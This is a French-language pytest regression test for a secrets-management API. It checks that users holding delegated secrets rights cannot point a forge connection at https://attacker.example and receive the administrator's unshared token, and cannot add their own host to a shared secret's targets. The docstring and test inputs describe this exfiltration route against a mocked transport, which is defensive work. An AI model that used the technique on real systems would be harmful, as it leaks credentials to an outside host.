"""Faille H11 : un droit délégué sur les secrets ne fait pas partir le secret de
l'administrateur où l'on veut.

L'attaque : Mallory a un profil avec `secrets:read` (pour consulter la liste des secrets)
et `connections:write`. Elle crée une connexion vers `https://attacker.example` et choisit
le jeton **non partagé** de l'administrateur ; la vérification de la connexion lui envoie le
jeton. Avec `secrets:write`, elle pouvait aussi ajouter son hôte aux cibles d'un secret
partagé (faille H4), puis l'y envoyer.

La règle (décision de Gael du 17/12/2026, en attendant le partage par les connexions) :
seul l'administrateur de l'instance (profil Administrateur, personnel ou d'équipe) choisit
un secret sans propriétaire non partagé, et lui seul pose les cibles d'un secret.
`secrets:read` sert à voir la liste ; `secrets:write` à créer, modifier, partager et
supprimer les secrets sans propriétaire.
"""

from __future__ import annotations

from collections.abc import AsyncIterator, Awaitable, Callable, Sequence
from typing import Any

import httpx
import pytest
from fastapi import FastAPI
from httpx import ASGITransport, AsyncClient, MockTransport

from tests.conftest import bootstrap_admin, create_plain_user, login

PASSWORD = "motdepasse-solide"
JETON = "ghp_jeton-de-l-administrateur"
FORGE = "https://forge.example.com"
ATTAQUANT = "https://attacker.example"
CONNECTIONS = ("connections:read", "connections:write")
READER = ("secrets:read", *CONNECTIONS)
WRITER = ("secrets:read", "secrets:write", *CONNECTIONS)

Join = Callable[..., Awaitable[AsyncClient]]


@pytest.fixture
async def admin(client: AsyncClient) -> AsyncClient:
    await bootstrap_admin(client)
    return client


@pytest.fixture
async def join(app: FastAPI) -> AsyncIterator[Join]:
    """Ouvre la session d'une personne, avec un profil aux capacités de `caps`."""
    opened: list[AsyncClient] = []

    async def _join(email: str, caps: Sequence[str]) -> AsyncClient:
        await create_plain_user(app, email, PASSWORD)
        async with app.state.pool.acquire() as conn:
            profile = await conn.fetchval(
                "INSERT INTO profiles (name, capabilities) VALUES ($1, $2) RETURNING id",
                email,
                list(caps),
            )
            await conn.execute("UPDATE users SET profile_id = $2 WHERE email = $1", email, profile)
        http = AsyncClient(transport=ASGITransport(app=app), base_url="http://test")
        opened.append(http)
        await login(http, email, PASSWORD)
        return http

    yield _join
    for http in opened:
        await http.aclose()


@pytest.fixture
def forges(app: FastAPI) -> list[str]:
    """Toutes les forges répondent comme GitHub ; l'hôte de chaque requête est noté."""
    seen: list[str] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen.append(request.url.host)
        if request.url.path.endswith("/user"):
            return httpx.Response(200, json={"login": "compte"})
        return httpx.Response(200, json=[])

    app.state.http_client_factory = lambda: AsyncClient(transport=MockTransport(handler))
    return seen


async def _admin_secret(admin: AsyncClient, slug: str = "forge-admin") -> None:
    created = await admin.post(
        "/api/secrets",
        json={"slug": slug, "label": "Jeton admin", "category": "github", "value": JETON},
    )
    assert created.status_code == 201, created.text


async def _connect(http: AsyncClient, url: str, slug: str = "forge-admin") -> Any:
    return await http.post(
        "/api/connections",
        json={"label": "Forge", "forge": "github", "url": url, "secret_slug": slug},
    )


async def _choices(http: AsyncClient, usage: str) -> list[str]:
    answer = await http.get(
        "/api/me/secrets/choices", params={"usage": usage, "category": "github"}
    )
    assert answer.status_code == 200, answer.text
    return [choice["slug"] for choice in answer.json()["secrets"]]


@pytest.mark.parametrize("caps", [READER, WRITER], ids=["secrets-read", "secrets-write"])
async def test_un_delegue_des_secrets_n_envoie_pas_le_secret_non_partage_chez_lui(
    admin: AsyncClient, join: Join, forges: list[str], caps: Sequence[str]
) -> None:
    """Avant la correction : connexion créée (201) et jeton envoyé à l'attaquant."""
    await _admin_secret(admin)
    mallory = await join("mallory@example.org", caps)

    refused = await _connect(mallory, ATTAQUANT)

    assert forges == []
    assert refused.status_code == 400, refused.text
    assert refused.json()["error"] == "connection_secret_invalid"
    for usage in ("person", "application"):
        assert await _choices(mallory, usage) == []


async def test_l_administrateur_de_l_instance_choisit_toujours_son_secret(
    admin: AsyncClient, forges: list[str]
) -> None:
    await _admin_secret(admin)
    assert await _choices(admin, "application") == ["forge-admin"]
    created = await _connect(admin, FORGE)
    assert created.status_code == 201, created.text
    assert forges and set(forges) == {"forge.example.com"}


async def test_seul_l_administrateur_de_l_instance_pose_les_cibles(
    admin: AsyncClient, join: Join
) -> None:
    """Avant la correction : `secrets:write` ajoutait son hôte aux cibles (200)."""
    await _admin_secret(admin)
    shared = await admin.put("/api/secrets/forge-admin/shared", json={"shared": True})
    assert shared.status_code == 200, shared.text
    chef = await join("chef@example.org", WRITER)

    refused = await chef.put(
        "/api/secrets/forge-admin/targets", json={"targets": [FORGE, ATTAQUANT]}
    )

    assert refused.status_code == 403
    listed = (await admin.get("/api/secrets")).json()["secrets"]
    assert [s["allowed_targets"] for s in listed] == [[]]
    # Le délégué garde la gestion du coffre : il voit la liste, crée et partage.
    assert [s["slug"] for s in (await chef.get("/api/secrets")).json()["secrets"]] == [
        "forge-admin"
    ]
    created = await chef.post(
        "/api/secrets",
        json={"slug": "autre", "label": "Autre", "category": "github", "value": JETON},
    )
    assert created.status_code == 201, created.text
    assert (await chef.put("/api/secrets/autre/shared", json={"shared": True})).status_code == 200
